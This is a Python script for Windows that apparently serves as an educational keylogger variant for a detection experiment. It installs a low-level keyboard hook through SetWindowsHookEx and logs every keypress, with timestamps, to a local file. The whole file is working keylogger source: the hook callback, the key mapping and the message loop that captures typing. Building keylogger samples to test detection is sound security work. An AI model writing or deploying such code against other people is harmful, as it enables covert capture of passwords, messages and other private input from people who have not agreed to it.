#!/usr/bin/env python3
"""
hook_keylogger_win.py — LOW-LEVEL KEYBOARD HOOK keylogger (Windows, educational).

A second USER-LEVEL implementation that uses the WinAPI SetWindowsHookEx / low-level
keyboard hook (WH_KEYBOARD_LL) — the technique real software keyloggers use, and one
that needs ring-3 hooking rather than polling.

This is an educational variant for your detection experiment. It runs on your own
machine and captures your own typing. It differs from keylogger_win_demo.py (which
polls GetAsyncKeyState) by using a true event-driven keyboard hook — a meaningful
implementation variation for testing detection.

REQUIRES: Windows + Python (built-in ctypes only, no pip packages).

USAGE:
    python hook_keylogger_win.py --duration 15
    -> type something, press ESC to stop
    -> events saved to hook_keystrokes.log
"""

import argparse
import ctypes
import ctypes.wintypes as wt
import sys
import time
from datetime import datetime
from pathlib import Path

WH_KEYBOARD_LL = 13
WM_KEYDOWN = 0x0100
WM_SYSKEYDOWN = 0x0104
VK_ESC = 0x1B

user32 = ctypes.WinDLL("user32", use_last_error=True)
kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)

# A small VK->char map (same idea as the polling demo).
CHARS = {
    0x41:'a',0x42:'b',0x43:'c',0x44:'d',0x45:'e',0x46:'f',0x47:'g',0x48:'h',
    0x49:'i',0x4A:'j',0x4B:'k',0x4C:'l',0x4D:'m',0x4E:'n',0x4F:'o',0x50:'p',
    0x51:'q',0x52:'r',0x53:'s',0x54:'t',0x55:'u',0x56:'v',0x57:'w',0x58:'x',
    0x59:'y',0x5A:'z',0x30:'0',0x31:'1',0x32:'2',0x33:'3',0x34:'4',0x35:'5',
    0x36:'6',0x37:'7',0x38:'8',0x39:'9',0x20:' ',0x0D:'<ENTER>',0x09:'<TAB>',
}
SPECIAL = {0x1B:'<ESC>',0x08:'<BACKSPACE>',0x2E:'<DEL>',0x25:'<LEFT>',0x27:'<RIGHT>'}


class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [("vkCode", wt.DWORD), ("scanCode", wt.DWORD),
                ("flags", wt.DWORD), ("time", wt.DWORD),
                ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong))]


HOOKPROC = ctypes.CFUNCTYPE(ctypes.c_long, ctypes.c_int, wt.WPARAM, wt.LPARAM)

log_path = Path("hook_keystrokes.log")
stop_flag = {"v": False}


def key_text(vk):
    if vk in SPECIAL:
        return SPECIAL[vk]
    return CHARS.get(vk, f"<VK:{vk}>")


def hook_proc(nCode, wParam, lParam):
    if nCode >= 0 and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
        kh = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
        text = key_text(kh.vkCode)
        if kh.vkCode == VK_ESC:
            stop_flag["v"] = True
        line = f"[{datetime.now().strftime('%H:%M:%S')}] {text}"
        print("    " + line)
        with open(log_path, "a", encoding="utf-8") as fh:
            fh.write(line + "\n")
    return user32.CallNextHookEx(ctypes.c_void_p(0), nCode, wParam, lParam)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--duration", type=int, default=None)
    args = ap.parse_args()

    print("=" * 58)
    print("  LOW-LEVEL KEYBOARD HOOK keylogger (Windows, your own machine)")
    print("=" * 58)
    print(f"  Captures your own typing. Log -> {log_path}")
    print("  Press ESC to stop.\n")

    callback = HOOKPROC(hook_proc)
    hmod = kernel32.GetModuleHandleW(None)
    hook = user32.SetWindowsHookExW(WH_KEYBOARD_LL, callback, hmod, 0)
    if not hook:
        sys.exit(f"[!] SetWindowsHookEx failed (error {ctypes.get_last_error()}). "
                 "Run as your normal user on Windows; some hooks need a message loop.")

    start = time.time()
    while not stop_flag["v"]:
        msg = wt.MSG()
        while user32.PeekMessageW(ctypes.byref(msg), 0, 0, 0, 1):
            user32.TranslateMessage(ctypes.byref(msg))
            user32.DispatchMessageW(ctypes.byref(msg))
        if args.duration and (time.time() - start) > args.duration:
            break
        time.sleep(0.01)

    user32.UnhookWindowsHookEx(hook)
    print("\n[*] Stopped.")


if __name__ == "__main__":
    main()
